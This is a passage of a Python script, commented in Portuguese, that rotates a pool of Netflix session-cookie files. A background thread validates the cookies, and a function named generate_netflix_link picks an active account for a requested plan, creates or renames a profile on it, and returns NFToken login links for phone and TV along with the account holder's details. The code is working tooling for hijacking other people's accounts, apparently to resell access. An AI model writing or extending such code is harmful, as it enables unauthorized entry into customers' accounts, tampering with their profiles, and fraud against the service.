            remove_invalid_cookie(cookie_file, err)
            continue

        if not acc_info:
            acc_info = get_cookie_account_info(content)

        if acc_info and cookie_rotator:
            result, _ = generate_nftoken_link(content)
            if result:
                cookie_rotator.add_valid_cookie(cookie_file, content, result, acc_info)
                seen_netflix_ids.add(netflix_id)
                stats['valid'] += 1

    if cookie_rotator:
        s = cookie_rotator.get_stats()
        safe_print(f"📊 Scan Netflix finalizado: {s['total_valid']} contas válidas")


# ============================================================
# ⭐ FUNÇÃO PÚBLICA — GERAR LINK
# ============================================================

def generate_netflix_link(plano: str) -> Dict:
    """
    Gera link Netflix a partir de uma conta.

    Args:
        plano: 'basic' | 'standard' | 'premium' | 'premium_br' | 'premium_en' | 'premium_es'

    Retorna:
        Sucesso:
          {
            "success": True,
            "phone_link": "https://netflix.com/...",
            "tv_link": "https://netflix.com/tv2?...",
            "expires": "09/10/2026 20:00:00",
            "plan": "Premium",
            "country": "Brazil 🇧🇷",
            "conta_usada": "netflix_001.txt",
            "email": "cliente@netflix.com",
            "perfil": "criado" | "renomeado" | ...,
            "attempts": 2
          }
        Falha:
          {"success": False, "error": "sem_contas" | ...}
    """
    try:
        if not cookie_rotator:
            return {"success": False, "error": "sistema_offline"}

        plano = (plano or "").lower().strip()
        stream = STREAM_MAP.get(plano)
        if not stream:
            return {"success": False, "error": "plano_invalido"}

        already_tried = set()

        for tentativa in range(1, MAX_ATTEMPTS_PER_LINK + 1):
            selected = cookie_rotator.get_next_cookie_by_stream(stream)
            if not selected:
                return {
                    "success": False,
                    "error": "sem_contas",
                    "message": f"Nenhuma conta {plano} disponível",
                }

            if selected["name"] in already_tried:
                if len(already_tried) >= 5:
                    break
                continue
            already_tried.add(selected["name"])

            file_path = Path(selected["file"])
            if not file_path.exists():
                cookie_rotator.remove_cookie(selected["name"])
                continue

            file_content, error = read_cookie_file(file_path)
            if error:
                continue

            # --- Gerenciar perfil ---
            perfil_info = None
            try:
                cookie_dict_perfil = extract_cookie_dict(file_content)
                if cookie_dict_perfil:
                    ok_perfil, info_perfil = criar_ou_atualizar_perfil(cookie_dict_perfil)
                    if ok_perfil:
                        perfil_info = info_perfil
            except Exception as e:
                safe_print(f"⚠️ Erro perfil: {e}")

            # --- Info da conta ---
            acc_info = get_cookie_account_info(file_content)
            if not acc_info or not acc_info.get("is_active"):
                remove_invalid_cookie(file_path, "Conta inativa")
                continue

            # --- Gera link ---
            result, gen_err = generate_nftoken_link(file_content)
            if not result:
                remove_invalid_cookie(file_path, f"Falha link: {gen_err}")
                continue

            tv_link = convert_to_tv_link(result["link"])

            # --- Feedback perfil ---
            perfil_feedback = "não alterado"
            if perfil_info:
                acao = perfil_info.get("acao", "")
                if acao == "criado":
                    perfil_feedback = f"➕ criado ({NOME_PERFIL})"
                elif acao == "renomeado":
                    perfil_feedback = f"✏️ renomeado ({NOME_PERFIL})"
                elif acao == "idioma_atualizado_ultimo":
                    perfil_feedback = "🌐 idioma ajustado"
                else:
                    perfil_feedback = acao

            return {
                "success": True,
                "phone_link": result["link"],
                "tv_link": tv_link,
                "expires": result["expires"],
                "plan": acc_info.get("plan", plano),
                "plan_type": acc_info.get("plan_type", plano),
                "country": acc_info.get("country", "N/A"),
                "country_code": acc_info.get("country_code", ""),
                "email": acc_info.get("first_name", "N/A"),
                "conta_usada": selected["name"],
                "perfil": perfil_feedback,
                "attempts": tentativa,
            }

        return {
            "success": False,
            "error": "sem_contas",
            "message": "Nenhuma conta válida encontrada após várias tentativas",
        }

    except Exception as e:
        safe_print(f"❌ Erro generate_netflix_link: {e}")
        return {"success": False, "error": f"excecao: {str(e)[:80]}"}


# ============================================================
# BACKGROUND CHECKER
# ============================================================

def start_background_checker():
    def _checker():
        time.sleep(3)
        try:
            safe_print("🔄 Verificação Netflix em background...")
            scan_and_update_valid_cookies()
        except Exception as e:
            safe_print(f"❌ Erro no scan Netflix: {e}")

    threading.Thread(target=_checker, daemon=True).start()


start_background_checker()